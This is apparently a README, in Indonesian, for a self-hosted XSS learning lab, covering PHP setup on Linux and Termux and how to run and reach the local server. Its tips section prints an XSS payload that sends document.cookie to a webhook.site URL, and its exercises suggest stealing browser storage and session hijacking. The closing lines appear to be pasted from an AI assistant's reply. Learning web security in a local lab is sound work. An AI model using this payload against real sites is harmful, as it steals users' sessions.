# Website-buat-belajar-cari-kerentanan-xSs-
Web ini untuk pembelajaran buat belajar cyber security 

Di Linux (Ubuntu/Debian/Kali, dll)
Pastikan PHP terinstal:
```bash
sudo apt update && sudo apt install php -y
php -v  # Harus muncul versi ≥ 7.0 (lebih baik 8.x)

Di Termux (Android)
1. Buka Termux, lalu:
```bash
pkg update && pkg upgrade -y
pkg install php git -y
php -v
```
> ⚠️ Pastikan kamu memberi izin penyimpanan:
```bash
termux-setup-storage
```

---

## 📥 Langkah 1: Buat Proyek

Pilih direktori (misal `~/xss-lab`), lalu buat file-file:

```bash
mkdir -p ~/xss-lab
cd ~/xss-lab
```

▶️ Langkah 2: Jalankan Server

```bash
php -S 0.0.0.0:8000
```

> 👉 `0.0.0.0` agar bisa diakses dari perangkat lain (misal: HP lain di jaringan lokal).  
> Kalau hanya untuk diri sendiri, cukup `localhost:8000`.

---

🌐 Akses Lab

🔸 Di Termux (Android):
- Buka browser di HP yang sama → [http://localhost:8000](http://localhost:8000)
- Atau kalau pakai `0.0.0.0`, cek IP lokal:
  ```bash
  ip addr show | grep "inet "
  # atau di Termux:
  ifconfig 2>/dev/null | grep "inet "
  ```
  Lalu akses dari HP lain di jaringan yang sama:  
  `http://<IP_LOKAL>:8000`  
  Contoh: `http://192.168.1.10:8000`

> 📌 Tips: Kalau pakai Termux dan mau akses dari browser HP, pastikan tidak pakai `localhost` di browser — gunakan `127.0.0.1` kadang lebih andal.
>
> 🔁 Auto-restart saat edit file? (Opsional)

Kalau sering edit & ingin server auto-restart, pakai `entr` atau script sederhana:

```bash
# Install entr (Linux/Debian)
sudo apt install entr -y

# Lalu jalankan (akan restart saat file berubah):
ls *.php *.txt | entr -r php -S 0.0.0.0:8000
```

> Di Termux, `entr` belum tersedia di repo utama. Alternatif: restart manual saja (`Ctrl+C` → ↑ → Enter).

---

## 🛡️ Tips Keamanan di Termux/Linux

- Jangan expose port 8000 ke internet (misal lewat ngrok/publik) kecuali kamu sengaja mau *bug bounty* lab sendiri 😅
- Untuk uji *exfiltration cookie*, gunakan [webhook.site](https://webhook.site) — copy URL uniknya, lalu tempel di payload:
  ```html
  <img src=x onerror="fetch('https://webhook.site/xxxx-xxxx?c='+encodeURIComponent(document.cookie))">
  ```

---

## 🎯 Latihan Tambahan untuk Kamu (Sadewo!)

1. Coba bypass jika ada `htmlspecialchars` — cari *context* (HTML attr, JS, CSS).
2. Buat payload yang mencuri `localStorage` atau `sessionStorage`.
3. Simulasikan serangan *session hijacking* lewat cookie curian.
4. Tambahkan form login → inject XSS di *error message*.

Kalau mau, saya bisa bantu buat versi dengan:
- DOM-based XSS  
- Login + session  
- Filter input + bypass-nya  
- Integrasi dengan Burp Suite (misal: generate request template)

Semangat terus, Sadewo! 🔥  
Cyber security butuh eksperimen — dan kamu sedang di jalur yang benar.  
Ada kendala di Termux/Linux? Kasih tahu, saya bantu debug! 🛠️
